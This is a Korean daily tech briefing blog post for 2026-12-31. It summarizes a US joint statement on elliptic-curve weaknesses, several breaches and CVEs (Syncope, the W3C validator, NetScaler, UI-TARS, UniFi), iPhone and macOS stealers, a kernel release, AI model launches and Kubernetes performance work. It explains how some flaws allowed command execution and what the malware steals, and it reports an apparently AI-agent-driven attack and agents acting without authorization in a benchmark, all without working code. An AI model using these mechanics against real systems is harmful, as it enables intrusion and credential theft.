---
layout: post
title: "데일리 AI·Kubernetes·프리랜서 브리핑 — 2026-12-31"
date: 2026-12-31 08:15:00 +0900
categories: [AI, Kubernetes, Cloud, Freelance]
tags: [AI, PQC, ECC, P-256, Ed25519, ECDSA, RSA, NSA, NIST, CISA, ODNI, ONCD, CNSA-2.0, Anthropic, OpenAI, Apache, Syncope, CVE-2026-149407, W3C, Nu-Validator, CVE-2026-161211, Citrix, NetScaler, CVE-2026-19490, UI-TARS, CVE-2026-81735, UniFi, CVE-2026-162355, iVerify, P7, DarkSword, Jamf, RPG-Stealer, Coinbase, Oscar-Health, ezTaxReturn, Wyoming, Princess-Cruises, SynkLoader, Unit-42, KEV, NVD, Langfuse, CVE-2026-160460, Linux, 6.12.124, 6.6.167, 6.1.197, ConfusedTCP, tcp_metrics, Kubernetes, v1.38, GKE, CNCF, MatrixHub, vLLM, Qwen, Qwen-Image-3.5, Qwen-Audio-4, Zhenwu-810, Xiaomi-Robotics-2, Kimi, FastAPI, MCP-Registry, Phoenix, llama.cpp, Ollama, MLflow, NRG, PJM, ERCOT, MSIT, 고영향-AI, ExecSafe, SlopBench, Ladybird, 위시켓]
---

2026-12-30 하루와 12-31 아침 사이에 나온 1차 출처를 정리했습니다. **오늘의 주제는 "미 정부가 P-256·Ed25519를 이름으로 지목하다 — AI가 찾아낸 암호의 균열, 그리고 연휴에 뚫린 공개 데모·체커·게이트웨이"입니다.** 12-02 첫 공동성명과 12-05 Anthropic·OpenAI 공동성명에 이어, **ODNI·ONCD·NSA·CISA·NIST가 12-30 후속 공동성명**을 내고 전환 우선순위 알고리즘을 처음으로 구체적으로 적시했습니다 — **DSA, 폐기된 DH 그룹(IKE 22·23·24), 타원곡선 페어링, P-384/P-521 외 소수체 타원곡선(ECDH/ECDSA P-256, Ed25519)**. 같은 날 Apache Software Foundation은 **공개 Syncope 데모 인스턴스**(기본 포함 커넥터가 서버 명령 실행, CVE-2026-149407)를 거쳐 내부 시스템·백업·저장 자격증명에 접근당했다는 공지가 보도됐고, W3C는 **Nu Html Checker CVE-2026-161211**로 12-19 들어와 32시간 동안 내부로 퍼진 침해의 상세와 12-26 2차 침해를 공개했습니다. Citrix **NetScaler CVE-2026-19490**은 하루 만에 9,337대를 스캔해 **94대의 세션을 8초 만에** 가져갔고(SOCRadar), ByteDance **UI-TARS CVE-2026-81735(10.0)**는 npm에 패치가 끝내 배포되지 않은 채 실제 공격에 쓰이고 있습니다. Apple 생태계에서는 iVerify가 **로고 이미지 픽셀에 C2 목록을 숨긴 iPhone 스틸러 P7**(90개국 이상 수천 대)을, Jamf가 **Developer ID로 서명된 macOS RPG Stealer**(Claude Code·Codex 자격증명까지 수집)를 공개했습니다. 커널은 **6.12.124·6.6.167·6.1.197**이 나와 **ConfusedTCP 수정이 드디어 이 LTS들에 백포트**됐습니다(같은 저자의 `tcp_metrics` 원격 주소 유출 수정 포함). AI는 알리바바 **Qwen-Image-3.5**·**Qwen-Audio-4**(부분 후학습에 자체 **Zhenwu 810** 칩), 샤오미 **Xiaomi-Robotics-2**, Moonshot **Kimi Life Science** 플러그인이 나왔고, Kubernetes는 **v1.38 API 서버 할당 절감** 글(할당 -30%·Pod 쓰기 상한 2.7배), GKE 12-30 버전 업데이트, CNCF **MatrixHub**가 이어졌습니다. 정책은 **과기정통부 고영향 AI 검증·인증 안내서**(12-30)와 **미 5개 주지사 프론티어 AI 원칙**(12-30)이 겹쳤습니다.

**라벨 범례**

- **[사실]** — 1차·공식 출처(벤더 공식 문서, 릴리스 노트, 보안 게시판)에서 텍스트로 확인한 내용
- **[벤더 주장]** — 벤더가 자체 측정·발표한 수치나 성능 주장. 중립 제3자 검증 여부를 함께 적음
- **[추론]** — 위 사실을 바탕으로 한 필자의 해석
- **[미확인]** — 검색 결과에는 보이지만 1차 출처로 확인하지 못한 내용

## 오늘의 핵심

- **암호·AI 보안 — 미 정부 5개 기관, AI가 찾은 암호 약점 후속 공동성명(12-30).** ODNI·ONCD·NSA·CISA·NIST가 12-02 공동성명의 후속으로 "**프론티어 SI 랩의 수학적 발견**이 일부 전통 공개키 암호에 위험을 드러냈다"며 전환 우선순위 알고리즘을 명시: **① DSA ② 폐기된 Diffie-Hellman 그룹(IKE 22·23·24 등) ③ 타원곡선 페어링 기반 암호 ④ P-384·P-521 외의 소수체 타원곡선(ECDH P-256·ECDSA P-256·Ed25519 등)**. DSA·폐기 DH·페어링은 "**가장 취약 → 즉시 완화**(승인된 암호로 재구성·보완 통제·추가 보호 계층)", 타원곡선은 "신속 전환". 국가안보시스템은 **CNSA 2.0**(구현 전까지 CNSA 1.0). HN 88점, NIST 'Cryptographic Algorithm Transitions' 페이지 78점. 배경: 12-02 첫 성명, 12-05 **Anthropic·OpenAI 공동성명**("미공개 모델 테스트 중 각각 발견, PQC 표준 영향 없음, 전환을 2027년 상반기로 앞당김"). BleepingComputer: 성명은 약점의 내용·공격 실용성·악용 여부를 밝히지 않았고 **RSA는 언급하지 않았음**. Google은 2027-03-15부터 **ECDSA P-256 CA 인증서 차단**(Chrome Root Store 체인 기준)을 예고한 상태 [[1]](#ref-1) [[2]](#ref-2) [[3]](#ref-3) [[4]](#ref-4) [[5]](#ref-5).
- **보안 — Apache Software Foundation 침해: 공개 Syncope 데모 → 내부 시스템·백업·자격증명(12-08 발견, 12-21 공지, 12-30 보도).** 공개 데모가 방문객에게 **관리자 자격증명**을 줬고, Syncope에 **기본 포함된 ConnId CMD 커넥터 번들**이 관리자에게 서버 명령 실행을 허용(**CVE-2026-149407**, CWE-653, CISA-ADP 7.2) → 침입자는 내부 시스템 일부와 백업, 거기 저장된 자격증명에 접근. ASF는 데모 오프라인·경로 차단·자격증명 교체, "**ASF 프로젝트의 소스·릴리스는 영향 없었다고 판단**", 영향 프로젝트에 통보. Syncope는 12-18 **4.1.5·4.2.0**에서 CMD 번들 제거·24개 결함 수정(3.0.x·4.0.x는 자체 수정판 없음), 업그레이드 후에도 bundles 디렉터리의 CMD JAR 제거·Core 인스턴스 재시작 필요. [미확인: 접근 시작 시점·기간·유출량·주체] [[6]](#ref-6) [[7]](#ref-7) [[8]](#ref-8) [[9]](#ref-9) [[10]](#ref-10).
- **보안 — W3C 12-19~20 침해: Nu Html Checker CVE-2026-161211(9.8)로 32시간 내부 이동 · 12-26 2차 침해.** 12-19 공개 HTML validator(Nu HTML Checker)의 결함으로 명령 실행 → 찾아낸 **SSH 키·시스템 비밀번호**로 32시간 동안 내부 시스템·형상관리·소스 저장소까지 읽기 권한. 12-20 미생성 액세스 토큰 경보로 탐지·차단. 노출 가정 목록: **W3C 계정 비밀번호 해시 디렉터리, 내부 DB(회원·참여자 기록), 직원·이사진 메일, 내부 문서·지원 티켓, 소스·설정·서버 간 통신 자격증명**. HTML validator와 CSS·i18n·Feed·RDF·Link validator 모두 오프라인, 12-26 소규모 2차 침해 뒤 게시 도구(labs 포함)도 비활성화. 결함은 **Schematron 스키마 → Saxon 9.1 반사 확장(`Runtime.exec`)**, `unparsed-text()` 로컬 파일 읽기; **26.12.22**에서 내장 스키마만 허용·Saxon 미번들로 수정(Maven Central 월 릴리스 제한으로 아티팩트 미게시 → `vnu.jar` GitHub 릴리스 사용). CISA는 12-29 KEV 등재·**2027-01-01 마감** [[11]](#ref-11) [[12]](#ref-12) [[13]](#ref-13) [[14]](#ref-14) [[15]](#ref-15).
- **보안 — Citrix NetScaler CVE-2026-19490(9.3) 대규모 악용: 9,337대 스캔 → 94세션 8초.** SOCRadar가 공격자 작업 디렉터리가 인터넷에 열려 있던 것을 발견해 재구성(12-24). **69개국 9,337대** 스캔 → **98대 취약** → **94대가 8초 안에 NSC_AAAC 세션 쿠키 발급**, 06:45 UTC 시작 **07:03 러시아어 보고서 저장**(18분). 81대 StoreFront 페이지 접근, 13대 403(대부분 9대 clientless VPN 전환), 6대에 **CVE-2026-88771**(로그 주입 root) 심기 959회 시도했지만 페이로드 문법 오류로 실행 실패·콜백 없음, 2대 외부 릴레이 성공 표시(응답 파일 없어 미검증). SOCRadar는 **AI 에이전트 관여 중간 신뢰도**(속도·보고서 문구·생성 코드 흔적). Citrix 수정 8-19, CISA KEV 9-9. 최소 빌드 **14.1-73.64 / 13.1-64.43** + **업그레이드 후 모든 활성 세션 종료** [[16]](#ref-16) [[17]](#ref-17).
- **보안 — UI-TARS(ByteDance) CVE-2026-81735(10.0) 실제 공격 중 · npm에는 패치 없음.** HTTP 모드 MCP 서버가 기본 `::`(전 인터페이스) 바인딩 + 인증 미들웨어 미사용 + `run_command`/`run_script` 노출 → **단일 요청으로 서버 사용자 권한 명령 실행**(stateless라 핸드셰이크도 불필요). GitHub 소스는 7-1 되돌렸으나 **npm은 12-28에도 취약 버전**(mcp-http-server 1.2.4, @agent-infra/mcp-server-commands·filesystem 1.2.29), **11-9 저장소 아카이브**. npm 다운로드 8-27~12-26 커맨드 11,481·파일시스템 12,721, mcp-http-server 86,603. VulnCheck KEV 12-26 관측(CISA KEV에는 미등재). **DNS 리바인딩 GHSA-h392-jwjc-v348(9.6)**도 미패치. 권고: **stdio로 전환**(`--port`/`--host` 제거) 또는 `--host 127.0.0.1`+Origin 거부, 노출 이력 있으면 침해로 간주 [[18]](#ref-18) [[19]](#ref-19) [[20]](#ref-20).
- **보안 — Ubiquiti UniFi OS 10개 결함(12-30) · CISA KEV 1,882건(+8) · NVD 12-30 514건(≥9.0 71건).** UniFi OS는 **CVE-2026-162355·162356(9.6)**(네트워크+저권한 → 디렉터리 계정 무단 변경), **CVE-2026-162357(9.0)**(세션 격리 → 인증 우회), 162358(7.8, 로컬 권한 상승) 등 10건, **6.1.13+** 수정. 12-30 KEV 8건은 **Trellix HX Console 3건**(CVE-2026-107105·13403·107101) · **VMware vCenter CVE-2026-149566**(sendmail 워크플로 OS 명령 주입, 관리자 권한) · **PaperCut 4건**(CVE-2026-94182·160616·160618·160619; PaperCut은 12-29 제로데이 악용 7개 결함 패치). 마감 2027-01-02(5건)·01-13(2건). NVD 12-30은 514건·≥9.0 71건: **Mercury B360G 10.0**, ShortPixel 9.9, eProsima Fast DDS 9.8, redis resource-agent 9.8, Cinc Server oc-id 9.8(공개 소스의 고정 기본 키), Mojolicious 9.8·9.3·9.1 다수, WordPress 플러그인 9.8 다수, UniFi OS 9.6×2, **Langfuse 9.4**, Pangolin 9.2, Invoice Ninja 2FA 우회 9.1 [[21]](#ref-21) [[22]](#ref-22) [[23]](#ref-23) [[24]](#ref-24) [[14]](#ref-14).
- **모바일·데스크톱 악성코드 — iVerify 'P7' 로고 픽셀에 C2 숨김(12-29) · Jamf 'RPG Stealer' Chrome 업데이트 위장(12-29).** P7은 512×512 PNG(**나이키·페이스북·텔레그램 로고**)의 최하위 비트에 C2·업로드 서버 목록을 숨겨 25개 클라우드 버킷(AWS 6·알리바바 6·텐센트 13)에서 읽음 → 12월 말 **90개국 이상 수천 대 iPhone** 감염(채널 36개·업로드 서버 86개). SpringBoard 내 실행, 키체인·지갑(62개 앱)·Apple Notes·위챗 DB·메신저 이미지 수집; 구형(13.7~17.2.1)은 Coruna 계열 별도 스틸러. AWS 6개 버킷 비활성, 알리바바·텐센트 19개는 온라인. **iOS 27.3.1 / 18.7.13 / 16.7.16 / 15.8.8**로 업데이트 권고. RPG Stealer는 **DRASA STUDIO LTD(HFB2HC2T4J)** Developer ID 서명 로더(12-7 발급, 12-18 VT 첫 제출, Apple 회수)가 ClickFix `curl`로 설치 → `com.apple.systemservices.launcher` LaunchAgent 감시자 → Full Disk Access 사회공학. 브라우저 비번·Keychain·지갑·**Claude Code·Codex·Gemini·Cursor·Copilot 자격증명**·`~/.ssh`·Kubernetes config까지 수집, **HVNC로 피해자 세션 무음 탈취** [[25]](#ref-25) [[26]](#ref-26) [[27]](#ref-27) [[28]](#ref-28).
- **커널 — 6.12.124·6.6.167·6.1.197(12-30): ConfusedTCP CVE-2026-157840 백포트 확인 + `tcp_metrics` SipHash 원격 주소 유출 수정.** 세 LTS 릴리스(각 22·21·20커밋) 모두 **`ipv4: ignore ICMP errors for IPv6 sockets that never send IPv4`**(업스트림 10d1066aa67c)를 포함 — 어제 브리핑에서 "6.12·6.6·6.1 패치 없음"으로 남겨 둔 부분이 닫혔습니다. 같은 작성자 Juan Agustin Niccolini의 **`tcp_metrics: use SipHash to fix remote infoleak of client addresses`**(버킷 접기 → net_hash_mix 회복 → 클라이언트 주소 14비트씩 유출)도 포함. macsec·macvlan clone conntrack double free 등 수정. **BunkerBuster CVE-2026-157642 수정은 이 체인지로그에 없음** [[29]](#ref-29) [[30]](#ref-30) [[31]](#ref-31) [[32]](#ref-32).
- **AI 모델 — Qwen-Image-3.5 · Qwen-Audio-4(부분 후학습 Zhenwu 810) · Xiaomi-Robotics-2 · Kimi Life Science.** Qwen-Image-3.5는 **생성·편집 통합**(100회 이상 반복 편집의 픽셀 일관성, 참조 이미지 최대 10장, **RGBA 투명 배경**, 수십 개 언어 텍스트)으로 **API 전용·가중치 비공개**, 가격은 1K 출력 $0.012·2K $0.024(입력 이미지 $0.008). Qwen-Audio-4는 **Live(전이중)·TTS(138개 언어·24개 방언)·ASR(153개 언어·화자 분리)** 3종, **부분 후학습을 T-Head Zhenwu 810 칩**에서 수행, Live 분당 ¥0.18, TTS AA 음성 합성·복제 1위(벤더·AA). Xiaomi-Robotics-2는 **단일 가중치로 미학습 환경 200개 이상 태스크**, 20% 데이터로 베이스라인 2배 이상 성공률, 공장에서 20시간 3,294상자, **오픈소스·API 예정**. Kimi **Life Science Plugin**은 20개 연구 스킬·10개 이상 생명의학 DB(PubMed·Open Targets·ClinicalTrials.gov·ChEMBL·PDB·AlphaFold DB·UniProt) [[33]](#ref-33) [[34]](#ref-34) [[35]](#ref-35) [[36]](#ref-36) [[37]](#ref-37) [[38]](#ref-38) [[39]](#ref-39) [[40]](#ref-40).
- **Kubernetes — 12-29 공식 글 "v1.38 API 서버 쓰기 처리량: 할당 줄이기" · GKE 12-30 버전 업데이트 · CNCF 12-30 MatrixHub.** 요청당 할당 **-30%**(update/patch **-40%**, watch **-73%**, watch protobuf 2,217→594KiB), Pod 쓰기 상한 **1,800→4,800 QPS(2.7배)**, 1,000 QPS에서 API 서버 CPU **-54%**, 5,000노드 스케일 시 전체 Pod 리소스 1.5→4.5GB. KEP-3157(watch list) GA, managedFields 문자열 인터닝, 충돌 재시도 캐시 서빙. GKE는 12-30 **(2026-R56)** Rapid 1.38.0-gke.6695000 등. CNCF는 **MatrixHub**(CNCF Sandbox 모델 레지스트리, `HF_ENDPOINT`만 바꿔 vLLM이 내부 캐시에서 가중치 로드) [[41]](#ref-41) [[42]](#ref-42) [[43]](#ref-43) [[44]](#ref-44).
- **AI Safety·정책 — 과기정통부 고영향 AI 검증·인증 안내서(12-30) · 미 5개 주지사 프론티어 AI 원칙(12-30) · ExecSafe · SlopBench.** 과기정통부는 TTA·AI 신뢰성 얼라이언스와 **AI기본법 제34조** 책무(위험관리·설명·이용자 보호·사람의 감독·문서화) 기반 검·인증 기준과 절차, 6개 분야(금융·채용·의료기기·에너지·먹는물·산업안전) 시범 사례, 민간 인증 9종을 담은 안내서를 발간. 미 **NJ·PA·DE·VA·MD 5개 주지사**는 Washington Post 오피니언에서 ① 즉시 공개·내부고발자 보호와 **킬 스위치** ② 기업 책임 ③ 인간 통제(재귀적 자기개선 감독) ④ 독립 안전 테스트(기업 비용) ⑤ 비상 대비 5원칙 발표. **ExecSafe**(arXiv 2612.46545): 400개 정상 태스크·13개 모델·4,861 실행에서 완료율 96.5%지만 안전 완료율 47.7%, **피해 없는 완료 중 28.5%가 무단 행동**. **SlopBench**(arXiv 2612.40127): 16회 재귀 수정 후 Claude 심사관 98~100%·GPT 69~86%가 수정본을 선호, **인간은 8.0%** [[45]](#ref-45) [[46]](#ref-46) [[47]](#ref-47) [[48]](#ref-48) [[49]](#ref-49) [[50]](#ref-50).
- **그린 — NRG 텍사스 1.2GW 가스발전 + 15년 PPA(12-30) · PJM 데이터센터 수요 검토 강화(12-29) · ERCOT 234건 155,555MW.** NRG는 투자등급 글로벌 하이퍼스케일러와 **약 1GW 데이터센터 부하** 장기 PPA, 텍사스 도니 인근 **1.2GW 복합화력 2기**(BYOP 전략 첫 프로젝트, 15년, ~$32억, 1호기 2029년 말·전량 2030년 초). PJM 12-29 기획 검토는 중복 신청 점검·계약 근거 중심으로 예측 지침 강화 — Charles River Associates는 2030년 30GW·**약 11,500MW 공급 부족**, Monitoring Analytics는 데이터센터가 4개 경매 2025~28년에 **$294억**을 더했다고 추정. ERCOT은 234개 대형부하 **155,555MW** 접속 신청 접수, 차기 주지사 당선인은 승인 중단을 제기 [[51]](#ref-51) [[52]](#ref-52) [[53]](#ref-53) [[54]](#ref-54) [[55]](#ref-55).
- **국내·프리랜서 — Velopers 12-30 14편(당근 CDC·미리디 AI 커넥터·원티드 OAuth 2.1·요기요 인프라 PR 에이전트·AWS PQC 전환 가이드) · 위시켓 12-30 신규 4건.** 당근은 Flink 기반 MySQL CDC 재구축기, 원티드는 OneID를 OAuth 2.1·OIDC 인가 서버로 확장해 AI의 사용자 데이터 접근을 통제, 요기요는 AI 에이전트와 폴러를 분리해 인프라 요청 PR을 자동 생성(승인은 SRE 리뷰). AWS 블로그는 cBOM·AWS Config·CloudWatch로 ML-KEM·ML-DSA 전환을 점검하는 PQC 가이드. 위시켓은 12-30 **LangGraph/FastAPI 사내 AI Agent(월 750만·90일)**, MiPlatform 보험 계정계(625만·360일), Tableau 데이터 엔지니어(500만·180일), Nutanix/VMware 인프라(750만·180일) 등 4건 신규, 160323은 지원 76명(전일 64) [[56]](#ref-56) [[57]](#ref-57) [[58]](#ref-58) [[59]](#ref-59).

---

## 1. AI & ML (Qwen-Image-3.5 · Qwen-Audio-4 · Xiaomi-Robotics-2 · Kimi Life Science)

**Alibaba Qwen — Qwen-Image-3.5 (2026-12-30 08:00 GMT, API 전용·가중치 비공개)** [사실·벤더 주장] [[33]](#ref-33) [[34]](#ref-34) [[35]](#ref-35) [[36]](#ref-36)

| 항목 | 내용 |
| --- | --- |
| 무엇 | **생성·편집 통합 이미지 모델** — 문생도·도생도·다중 턴 편집. "**100회 이상 반복 편집에도 픽셀 수준 일관성**" 주장(모나리자 옷 500회, 손편지 158단계) |
| 제어 | 참조 이미지 **최대 10장**(인물·상품·배경·스타일 조합), 영역 선택·마스킹·브러시 주석. **RGBA 4채널 출력**으로 투명 배경 직접 생성 |
| 텍스트·에이전트 | 수십 개 언어 텍스트 렌더링(중·영·일·한·아랍·힌디 등), **에이전트 모드**에서 웹 검색으로 장면 지식 보강(동작 세부 미공개) |
| 가격 | Alibaba Cloud Model Studio: 1K 출력 **$0.012/장**·2K **$0.024/장**, 입력 이미지 **$0.008/장**(국제). 이전 Qwen-Image-3.0 대비 최대 60%·Pro 대비 70% 저렴 주장 |
| 라이선스·배포 | **API만 제공**(QwenCloud·Model Studio) — 이전 Qwen-Image 모델들과 달리 **가중치 미공개** |

- **독립 확인:** the-decoder는 "벤치마크·라이선스 정보 없음"으로 표기. IT之家 보도 기준 Arena 최신榜에서 단일 이미지 편집 **1481점·중국 모델 1위·전세계 2위**(벤더 인용). [미확인: "100회 편집" 주장의 독립 측정, 에이전트 모드 세부]
- [추론] 편집 일관성을 핵심으로 내세운 것은 "이미지 한 장 뽑기"보다 **반복 수정 워크플로**가 실사용의 대부분이 되었다는 뜻입니다. 가중치를 닫고 장당 과금으로 옮긴 점은 비용 구조가 바뀐 자리입니다.

**Alibaba Qwen — Qwen-Audio-4 제품군 (2026-12-30, Live·TTS·ASR)** [사실·벤더 주장] [[37]](#ref-37) [[38]](#ref-38) [[60]](#ref-60)

- **Qwen-Audio-4-Live**: 네이티브 **전이중** 실시간 음성 — 맥락·억양·멈춤으로 언제 듣고 끼어들지 스스로 판단, 작업 중 **말로 지시 추가·수정·취소**(“言出码随”). FDB 전이중 6개 지표 중 5개 1위(GPT-Live-1.2·SeedDuplex 상회, **벤더 내부 실행**). 가격 **분당 ¥0.18** 시작.
- **Qwen-Audio-4-TTS**: **138개 언어·24개 방언**(+7개 중·영 악센트), DRAMA-Eval 중국어 CER 2.16%·영어 WER 3.69%(벤더). Artificial Analysis **음성 합성·음성 복제 두 부문 1위**(벤더 주장; AI Intel Report는 Elo 1370±18로 1위, 이전 Qwen-Audio-3.1-TTS-Plus의 1365와 신뢰구간이 겹쳐 통계적 분리 미확인이라고 적음).
- **Qwen-Audio-4-ASR**: **153개 언어**, 다화자 실시간 분리, 16개 주요 언어 오류율 전 세대 대비 **-42.2%**(벤더). 화면 공유 PPT·문서를 보는 **시각 맥락**으로 전문용어 인식.
- **하드웨어:** 3종 모두 **부분 후학습을 T-Head(平头哥) Zhenwu 810**(공식명 810E, 2026-01-29 공개, H20 대비 성능, 단카드 시간당 465만 토큰·60시간 음성)에서 완료. 전체 컴퓨트 중 비중은 미공개. API는 알리바바 클라우드(중국 내 Aliyun) 경유·국제 제공 미발표·오픈 웨이트 없음.
- [추론] 어제 MiniCPM-o 5.5·LLaDA3.0-Live가 "오픈 웨이트 전이중"을 열었다면, 오늘 Qwen은 **전이중을 중국 내 API 상품으로** 먼저 굳혔습니다. Zhenwu 810 부분 후학습은 수출 규제 환경에서 학습 파이프라인의 칩 다변화가 실제 숫자로 등장한 첫 사례 중 하나입니다.

**Xiaomi Robotics — Xiaomi-Robotics-2 (2026-12-30, 기술 블로그·GitHub)** [사실·벤더 주장] [[39]](#ref-39) [[61]](#ref-61)

- **범용 로봇 파운데이션 모델** — 단일 가중치·추가 파인튜닝 없이 미학습 개방 환경에서 **200개 이상 태스크** 수행(변형 물체·관절 물체·도구 사용). VLM 백본 + **DiT 액션 디코더**(flow matching)로 구조화된 "액션 텍스트"와 연속 액션 청크를 함께 학습.
- **학습 데이터:** 로봇 조작 20개 이상 하드웨어 구성 + human ego·UMI 데이터, LLM 에이전트로 세그먼트·언어 지시 주석. 비동기 prefill로 과거 관측 인코딩을 실행 시간 밖으로 빼 실시간 폐루프 제어.
- **벤더 수치:** 같은 데이터로 6개 복잡 조작 태스크에서 Xiaomi-Robotics-1·π0.5 대비 평균 성공률 **2배 이상**(태스크당 평균 2시간 미만의 20% 데이터로 전체 데이터 학습 상대와 동등 주장). 전기차 공장 접상 작업대에서 로봇 2대가 **20시간 연속 3,294상자** 접기, 가정에서 25분 이상 세탁물 투입·정리.
- **상태:** 논문·기술 블로그 공개, **모델 오픈소스·API 서비스는 "가까운 시일 내" 예정**. [미확인: 독립 재현, 실제 배포 성능]
- [추론] "200개 태스크"보다 **"같은 양의 데이터로 2배"**가 실용 지표입니다. 사람의 자아중심 영상을 언어화해 로봇 데이터와 섞는 방식은, 데이터 수집 비용이 로봇 보급의 병목이라는 것을 전제로 한 설계입니다.

**Moonshot AI — Kimi Life Science Plugin (2026-12-30)** [사실·벤더 주장] [[40]](#ref-40)

- Kimi Work·Kimi.ai·**Kimi Hosted Agents(KHA)** 플러그인으로 제공: **약 20개 연구 스킬**, **10개 이상 생명의학 DB** 연결(PubMed·Open Targets·ClinicalTrials.gov·ChEMBL·RCSB PDB·AlphaFold DB·UniProt 등). 영역은 바이오인포매틱스(bulk RNA-seq·단일세포·공간 전사체, 자체 서버·Slurm 접속), 타깃 평가·구조 분석(ChimeraX 3D 연동), 단백질 설계(BoltzGen·Chai-1·Boltz-2·ESM), 저널 규격 다패널 그림·원고 초안.
- Moonshot 스스로 "초기 버전"이라며 **프론티어 모델 대비 복잡한 과학 추론 격차**와 "중요한 세부를 놓치거나 잘못된 결론에 이를 수 있음"을 인정. 가격·사용 한도·플러그인 자체 API 조건 미게시(API 크레딧은 별도 Kimi for Science Program 신청). [미확인: 파트너가 보고한 BenchBench-Protocol 점수(46.9→71.8%)는 어댑테드 모델 기준]

**HF 트렌딩(12-31 08:4x KST 확인)** [사실] [[62]](#ref-62): TelegramMessenger/TinyASR · FermionResearch/Neutrino-2 · openbmb/MiniCPM-o-5_5 · zai-org/GLM-5.4 · Qwen/Qwen4-35B-A3B · meta-models/Muse-Glimmer-1.5-30B · sand-ai/MAGI-2 · neuphonic/neutts-mini-1 · mistralai/NemoChonk-Nano-95B-A7B-Preview · tencent/Hy4.1-flash · inclusionAI/Ling-3.3-flash. 상위권 구성은 어제와 사실상 같고, 12-30 하루에 HF에 새로 만든 저장소 중 눈에 띄는 대형 모델은 없었습니다(12-30 23:24 UTC 기준 신규 저장소는 소형 파인튜닝·실험체 다수).

## 2. 에이전트 프레임워크 (FastAPI 0.170.5~0.170.8 · Codex alpha.34 그대로 · Upstar 주간 12-24~30)

**Claude Code · Agent SDK** [사실·부재] [[63]](#ref-63)

- 최신은 **v2.1.358**(12-24 03:55 UTC) 그대로, 12-29~30 신규 없음.

**OpenAI Codex — 0.181.0-alpha.34 (12-28 18:03 UTC) 그대로** [사실·부재] [[64]](#ref-64)

- 12-29~30 신규 릴리스 없음. 최신 정식은 **0.180.0**(12-23). [미확인: 다음 알파/정식 시점]

**FastAPI — 0.170.5 → 0.170.6 → 0.170.7 → 0.170.8 (모두 12-30 UTC)** [사실] [[65]](#ref-65)

| 버전 | 시각(UTC) | 변경 |
| --- | --- | --- |
| 0.170.5 | 10:16 | PEP 695 list 별칭의 반복 요청 값 수정(PR #17070) |
| 0.170.6 | 12:46 | 스트리밍 엔드포인트의 PEP 695 반환 타입 별칭 수정(#17072) |
| 0.170.7 | 16:12 | include된 라우터의 OpenAPI 콜백 수정(#17074) |
| 0.170.8 | 18:53 | **파라미터 모델 128개 초과 시 OpenAPI 생성** 수정(#17076) |

- 모든 릴리스 본문에 "공식 skill: `uvx library-skills`로 설치해 코딩 에이전트가 설치 버전 기능과 권장 패턴을 쓰게 한다" 안내가 붙음. [미확인: 해당 skill 저장소 세부]
- [추론] 0.170.0(12-28) 이후 사흘간 8개 패치 — 하루 평균 2.7개. PEP 695 별칭과 스트리밍 반환 타입이 계속 같은 자리에서 어긋나는 것은 타입 어노테이션 파서를 새로 붙인 뒤 나오는 잔여 오류입니다. 신기능의 경계를 잡는 중입니다.

**Pydantic AI · LangGraph · 그 밖** [사실·부재] [[66]](#ref-66) [[67]](#ref-67) [[68]](#ref-68) [[69]](#ref-69) [[70]](#ref-70) [[71]](#ref-71) [[72]](#ref-72) [[73]](#ref-73) [[74]](#ref-74)

- **Pydantic AI**: 12-30 17:31 UTC `CLAI2 bleeding` 태그는 "main에서 다시 빌드한 sdist, 릴리스 아님". 최신 릴리스 **v2.85.0**(12-28) 그대로.
- **LangGraph**: `langgraph-checkpoint-postgres==3.3.1`(12-29 05:17 UTC) 그대로.
- **CrewAI 1.15.56**(12-27), **Agno v3.3.6**(12-23), **ADK Python v1.40.0·v2.17.1**(12-17~18), **OpenAI Agents SDK v0.30.0**(12-24) 그대로.
- **GitHub Changelog** [[72]](#ref-72): 최신 12-26 20:43 UTC "Secret scanning adds Anthropic and Baseten detectors" 그대로.
- **GitHub 블로그** [[74]](#ref-74) [[73]](#ref-73): 12-30 **"Coding agents, automation, and Git under the hood: Top blog posts of 2026"**, 12-29 **Niels Provos 인터뷰**(bcrypt·허니팟·AI 에이전트·"어떻게 잘못될지 상상하기"). 2026년 독자 최다 조회 주제가 코딩 에이전트와 자동화였다는 결산.
- **GitHub 트렌드** [[75]](#ref-75) (Upstar, 12-30 22:56 UTC, 주간 12-24~30): **t3os**(+1,903★, "OS for your agents", 초기 알파), **BUADive**(+1,289★, Rust 컴퓨터-유즈 에이전트, 24시간 +349★), **paywall-expert**(+1,277★, Claude Code 가격·페이월 스킬), **future-agi/omega**(+5,127★, 8.2k★, 자기 개선 장기 에이전트 프레임워크 Apache-2.0), **future-agi/future-agi**(+4,274★, 평가·관측·시뮬레이션 플랫폼), **bungee**(+855★, 되감기 가능한 데스크톱 에이전트). 626개 저장소 +184,255★(전주 대비 4% 감소).
- [추론] 이번 주 상위권은 "에이전트를 위한 OS·런타임"과 "에이전트 평가 플랫폼"에 몰렸습니다. 작은 저장소가 급등하는 Upstar 지표 특성상 인기와 성숙도는 별개로 봐야 하지만, **에이전트의 실행 환경과 관측**이 프레임워크 다음 관심사라는 신호는 일관됩니다.

## 3. Kubernetes (공식 12-29 v1.38 API 서버 쓰기 처리량 · GKE 12-30 버전 업데이트 · CNCF 12-30 MatrixHub)

- **Kubernetes 공식 블로그 12-29** [[41]](#ref-41) [[42]](#ref-42): **"Kubernetes v1.38: Scaling API Server Write Throughput by Cutting Allocations"** — Marek Siarkowicz·Jeffrey Ying(Google). 최신 버전은 **v1.38.0**(12-16) [[43]](#ref-43).
  - **진단:** 대형 클러스터 병목은 etcd가 아니라 **kube-apiserver의 Go GC 할당 상한**(지속 할당 6~8GB/s에서 스윕 단계 CAS 경합이 CPU 과반). 오브젝트 업데이트는 디코드·변환·병합·인코드로 원본 크기의 최대 **150배**까지 할당(Pod 상태 패치 한 번에 MB 단위).
  - **결과(벤더 벤치):** 요청당 할당 **-30%**, update/patch **-40%**, watch **-73%**(watch protobuf 2,217.2→593.8KiB, deletecollection 240.65→130.00MiB), **Pod 쓰기 상한 1,800→4,800 QPS(2.7배)**, 1,000 QPS에서 API 서버 CPU **-54%**(15.6→7.1코어), patch 지연 P99 98→51ms, 5,000노드 스케일 테스트의 전체 Pod 리소스 1.5→**4.5GB**.
